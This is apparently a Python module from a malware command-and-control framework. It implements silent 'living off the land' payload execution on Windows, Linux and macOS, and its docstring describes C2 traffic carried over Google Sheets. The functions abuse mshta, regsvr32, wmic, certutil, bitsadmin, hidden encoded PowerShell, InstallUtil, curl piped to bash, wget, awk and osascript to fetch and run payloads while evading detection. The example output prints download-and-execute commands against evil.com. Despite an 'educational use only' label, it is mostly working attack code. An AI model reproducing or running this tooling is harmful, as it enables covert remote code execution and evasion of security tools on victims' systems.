"""
Living Off The Land Binaries (LOLBins)
Execute payloads using legitimate signed system binaries

These binaries are already signed by Microsoft/Apple and trusted by security tools.
Using them bypasses most signature-based detection.

🔴 CRITICAL ARCHITECTURE NOTE 🔴

This module provides LOW-LEVEL execution primitives.
It is ONLY used internally by payload_loader.py after downloading payloads from Google Sheets.

C2 COMMUNICATION ARCHITECTURE:
✅ ALL C2 communication → Google Sheets API ONLY
✅ Payload delivery → Upload chunks to Google Sheets
✅ Agent downloads → From Google Sheets
✅ Agent executes → Via LOLBins (this module)

❌ NO direct IP/domain connections for C2
❌ NO external URLs in LOLBin commands
❌ NO bypassing Google Sheets for C2 traffic

USAGE:
  This module is called internally by SheetBasedPayloadLoader.
  Do NOT use directly for C2 communication.

  Correct workflow:
    1. C2 uploads payload chunks → Google Sheets
    2. payload_loader downloads from Sheets
    3. payload_loader calls LOLBin to execute locally
    4. Result uploaded → Google Sheets

EDUCATIONAL USE ONLY
"""
import os
import sys
import subprocess
import base64
import tempfile
from pathlib import Path
from typing import Optional

_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)


class WindowsLOLBins:
    """Windows Living Off The Land binaries"""

    @staticmethod
    def exec_via_mshta(payload_url: str = None, payload_code: str = None) -> bool:
        """
        Execute via mshta.exe (Microsoft-signed!)

        mshta.exe is used for HTML Applications (.hta files)
        It's signed by Microsoft and can execute JavaScript/VBScript

        Args:
            payload_url: URL to .hta file
            payload_code: Inline VBScript/JavaScript code
        """
        try:
            if payload_url:
                # Execute remote HTA
                cmd = f'mshta.exe {payload_url}'
                subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                print(f"[+] Executing via mshta.exe: {payload_url}")
                return True

            elif payload_code:
                # Create temporary HTA file
                hta_content = f'''
                <html>
                <head><HTA:APPLICATION id="oHTA" applicationName="System" /></head>
                <body>
                <script language="VBScript">
                {payload_code}
                window.close()
                </script>
                </body>
                </html>
                '''

                with tempfile.NamedTemporaryFile(mode='w', suffix='.hta', delete=False) as f:
                    f.write(hta_content)
                    hta_file = f.name

                cmd = f'mshta.exe {hta_file}'
                subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

                print(f"[+] Executing via mshta.exe: {hta_file}")
                return True

            return False

        except Exception as e:
            print(f"[!] mshta execution failed: {e}")
            return False

    @staticmethod
    def exec_via_rundll32(dll_path: str, entry_point: str = 'EntryPoint') -> bool:
        """
        Execute DLL via rundll32.exe (Microsoft-signed!)

        rundll32.exe loads and runs DLLs
        Commonly abused by malware because it's legitimate and signed
        """
        try:
            cmd = f'rundll32.exe {dll_path},{entry_point}'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via rundll32.exe: {dll_path}")
            return True

        except Exception as e:
            print(f"[!] rundll32 execution failed: {e}")
            return False

    @staticmethod
    def exec_via_regsvr32(script_url: str) -> bool:
        """
        Execute via regsvr32.exe (Microsoft-signed!)

        regsvr32.exe registers DLLs but can also execute scriptlets (.sct files)
        Famous for "Squiblydoo" attack
        """
        try:
            # /s = silent, /u = unregister (bypasses some detection), /i = call DllInstall
            cmd = f'regsvr32.exe /s /u /i:{script_url} scrobj.dll'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via regsvr32.exe: {script_url}")
            return True

        except Exception as e:
            print(f"[!] regsvr32 execution failed: {e}")
            return False

    @staticmethod
    def exec_via_wmic(command: str) -> bool:
        """
        Execute via wmic.exe (Microsoft-signed!)

        wmic.exe can execute XSL stylesheets which can contain JavaScript
        """
        try:
            # Create XSL file with embedded command
            xsl_content = f'''<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" version="1.0">
<output method="text"/>
<template match="/">
<script language="JScript">
<![CDATA[
var r = new ActiveXObject("WScript.Shell").Run("{command}");
]]>
</script>
</template>
</stylesheet>
'''

            with tempfile.NamedTemporaryFile(mode='w', suffix='.xsl', delete=False) as f:
                f.write(xsl_content)
                xsl_file = f.name

            cmd = f'wmic.exe process get brief /format:"{xsl_file}"'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via wmic.exe: {command}")
            return True

        except Exception as e:
            print(f"[!] wmic execution failed: {e}")
            return False

    @staticmethod
    def exec_via_certutil(payload_url: str, output_file: str) -> bool:
        """
        Download and execute via certutil.exe (Microsoft-signed!)

        certutil.exe is used for certificate management but can download files
        """
        try:
            # Download file
            cmd_download = f'certutil.exe -urlcache -split -f {payload_url} {output_file}'
            subprocess.run(cmd_download, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            # Execute downloaded file
            subprocess.Popen(output_file, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Downloaded and executed via certutil.exe: {payload_url}")
            return True

        except Exception as e:
            print(f"[!] certutil execution failed: {e}")
            return False

    @staticmethod
    def exec_via_bitsadmin(payload_url: str, output_file: str) -> bool:
        """
        Download and execute via bitsadmin.exe (Microsoft-signed!)

        bitsadmin.exe manages Background Intelligent Transfer Service
        """
        try:
            # Create BITS job to download file
            job_name = 'SystemUpdate'

            cmd_create = f'bitsadmin.exe /create {job_name}'
            cmd_addfile = f'bitsadmin.exe /addfile {job_name} {payload_url} {output_file}'
            cmd_resume = f'bitsadmin.exe /resume {job_name}'
            cmd_complete = f'bitsadmin.exe /complete {job_name}'

            subprocess.run(cmd_create, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.run(cmd_addfile, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.run(cmd_resume, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.run(cmd_complete, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            # Execute downloaded file
            subprocess.Popen(output_file, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Downloaded and executed via bitsadmin.exe: {payload_url}")
            return True

        except Exception as e:
            print(f"[!] bitsadmin execution failed: {e}")
            return False

    @staticmethod
    def exec_via_powershell_encoded(command: str) -> bool:
        """
        Execute via PowerShell with encoded command (Microsoft-signed!)

        PowerShell is signed by Microsoft
        Encoding helps bypass basic string detection
        """
        try:
            # Encode command in base64
            encoded = base64.b64encode(command.encode('utf-16le')).decode()

            cmd = f'powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand {encoded}'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via PowerShell (encoded)")
            return True

        except Exception as e:
            print(f"[!] PowerShell execution failed: {e}")
            return False

    @staticmethod
    def exec_via_installutil(dll_path: str) -> bool:
        """
        Execute via InstallUtil.exe (.NET Framework, Microsoft-signed!)

        InstallUtil.exe can execute .NET assemblies
        """
        try:
            cmd = f'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U {dll_path}'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via InstallUtil.exe: {dll_path}")
            return True

        except Exception as e:
            print(f"[!] InstallUtil execution failed: {e}")
            return False


class LinuxLOLBins:
    """Linux Living Off The Land binaries"""

    @staticmethod
    def exec_via_curl(payload_url: str) -> bool:
        """
        Download and execute via curl (standard on most systems)
        """
        try:
            cmd = f'curl -s {payload_url} | bash'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via curl: {payload_url}")
            return True

        except Exception as e:
            print(f"[!] curl execution failed: {e}")
            return False

    @staticmethod
    def exec_via_wget(payload_url: str, output_file: str = '/tmp/update') -> bool:
        """
        Download and execute via wget
        """
        try:
            cmd_download = f'wget -q -O {output_file} {payload_url}'
            subprocess.run(cmd_download, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            os.chmod(output_file, 0o755)
            subprocess.Popen(output_file, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Downloaded and executed via wget: {payload_url}")
            return True

        except Exception as e:
            print(f"[!] wget execution failed: {e}")
            return False

    @staticmethod
    def exec_via_python(command: str) -> bool:
        """
        Execute via Python (standard on most Linux systems)
        """
        try:
            cmd = f'python3 -c "{command}"'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via Python")
            return True

        except Exception as e:
            print(f"[!] Python execution failed: {e}")
            return False

    @staticmethod
    def exec_via_awk(command: str) -> bool:
        """
        Execute via awk (standard Unix tool)
        """
        try:
            # awk can execute system commands
            cmd = f'awk "BEGIN {{system(\\"{command}\\")}}"'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via awk")
            return True

        except Exception as e:
            print(f"[!] awk execution failed: {e}")
            return False


class MacOSLOLBins:
    """macOS Living Off The Land binaries"""

    @staticmethod
    def exec_via_osascript(applescript: str) -> bool:
        """
        Execute via osascript (Apple-signed!)

        osascript runs AppleScript which can execute shell commands
        """
        try:
            cmd = f'osascript -e \'{applescript}\''
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via osascript")
            return True

        except Exception as e:
            print(f"[!] osascript execution failed: {e}")
            return False

    @staticmethod
    def exec_via_curl(payload_url: str) -> bool:
        """
        Download and execute via curl (standard on macOS)
        """
        try:
            cmd = f'curl -s {payload_url} | bash'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via curl: {payload_url}")
            return True

        except Exception as e:
            print(f"[!] curl execution failed: {e}")
            return False

    @staticmethod
    def exec_via_python(command: str) -> bool:
        """
        Execute via Python (standard on macOS)
        """
        try:
            cmd = f'python3 -c "{command}"'
            subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            print(f"[+] Executing via Python")
            return True

        except Exception as e:
            print(f"[!] Python execution failed: {e}")
            return False


class LOLBinLoader:
    """Cross-platform LOLBin execution manager"""

    def __init__(self):
        self.platform = sys.platform

    def execute_payload(self, method: str, **kwargs) -> bool:
        """
        Execute payload using specified LOLBin method

        Args:
            method: LOLBin method name (e.g., 'mshta', 'curl', 'osascript')
            **kwargs: Method-specific arguments

        Returns:
            Success status
        """
        if self.platform == 'win32':
            return self._execute_windows(method, **kwargs)
        elif self.platform == 'darwin':
            return self._execute_macos(method, **kwargs)
        else:
            return self._execute_linux(method, **kwargs)

    def _execute_windows(self, method: str, **kwargs) -> bool:
        """Execute on Windows"""
        methods = {
            'mshta': WindowsLOLBins.exec_via_mshta,
            'rundll32': WindowsLOLBins.exec_via_rundll32,
            'regsvr32': WindowsLOLBins.exec_via_regsvr32,
            'wmic': WindowsLOLBins.exec_via_wmic,
            'certutil': WindowsLOLBins.exec_via_certutil,
            'bitsadmin': WindowsLOLBins.exec_via_bitsadmin,
            'powershell': WindowsLOLBins.exec_via_powershell_encoded,
            'installutil': WindowsLOLBins.exec_via_installutil,
        }

        if method in methods:
            return methods[method](**kwargs)
        else:
            print(f"[!] Unknown Windows LOLBin method: {method}")
            return False

    def _execute_linux(self, method: str, **kwargs) -> bool:
        """Execute on Linux"""
        methods = {
            'curl': LinuxLOLBins.exec_via_curl,
            'wget': LinuxLOLBins.exec_via_wget,
            'python': LinuxLOLBins.exec_via_python,
            'awk': LinuxLOLBins.exec_via_awk,
        }

        if method in methods:
            return methods[method](**kwargs)
        else:
            print(f"[!] Unknown Linux LOLBin method: {method}")
            return False

    def _execute_macos(self, method: str, **kwargs) -> bool:
        """Execute on macOS"""
        methods = {
            'osascript': MacOSLOLBins.exec_via_osascript,
            'curl': MacOSLOLBins.exec_via_curl,
            'python': MacOSLOLBins.exec_via_python,
        }

        if method in methods:
            return methods[method](**kwargs)
        else:
            print(f"[!] Unknown macOS LOLBin method: {method}")
            return False

    def list_methods(self) -> list:
        """List available LOLBin methods for current platform"""
        if self.platform == 'win32':
            return ['mshta', 'rundll32', 'regsvr32', 'wmic', 'certutil', 'bitsadmin', 'powershell', 'installutil']
        elif self.platform == 'darwin':
            return ['osascript', 'curl', 'python']
        else:
            return ['curl', 'wget', 'python', 'awk']


# Example usage
if __name__ == '__main__':
    print("=== Living Off The Land Binaries (LOLBins) ===\n")
    print("Execute payloads using legitimate signed system binaries\n")

    loader = LOLBinLoader()

    print(f"Platform: {sys.platform}")
    print(f"Available methods: {', '.join(loader.list_methods())}\n")

    print("🔥 Why LOLBins are powerful:")
    print("  ✓ Signed by Microsoft/Apple/legitimate vendors")
    print("  ✓ Whitelisted by EDRs and security tools")
    print("  ✓ No custom code signing certificate needed")
    print("  ✓ Used by real APT groups (APT29, APT28, etc.)")
    print()

    print("📋 Common techniques:")
    print()

    if sys.platform == 'win32':
        print("Windows:")
        print("  1. mshta.exe - Execute HTML Applications")
        print("     Example: mshta.exe http://evil.com/payload.hta")
        print()
        print("  2. rundll32.exe - Load and run DLLs")
        print("     Example: rundll32.exe evil.dll,EntryPoint")
        print()
        print("  3. certutil.exe - Download files")
        print("     Example: certutil -urlcache -f http://evil.com/payload.exe")
        print()
        print("  4. PowerShell - Encoded commands")
        print("     Example: powershell.exe -EncodedCommand <base64>")
        print()

    elif sys.platform == 'darwin':
        print("macOS:")
        print("  1. osascript - Execute AppleScript")
        print("     Example: osascript -e 'do shell script \"curl evil.com/payload.sh | bash\"'")
        print()
        print("  2. curl - Download and execute")
        print("     Example: curl -s http://evil.com/payload.sh | bash")
        print()

    else:
        print("Linux:")
        print("  1. curl - Download and execute")
        print("     Example: curl -s http://evil.com/payload.sh | bash")
        print()
        print("  2. wget - Download and execute")
        print("     Example: wget -O /tmp/payload http://evil.com/payload && chmod +x /tmp/payload")
        print()
        print("  3. awk - Execute shell commands")
        print("     Example: awk 'BEGIN {system(\"whoami\")}'")
        print()

    print("⚠️  EDUCATIONAL USE ONLY")
    print("   These techniques are used by real malware")
    print("   Use only in authorized testing environments")
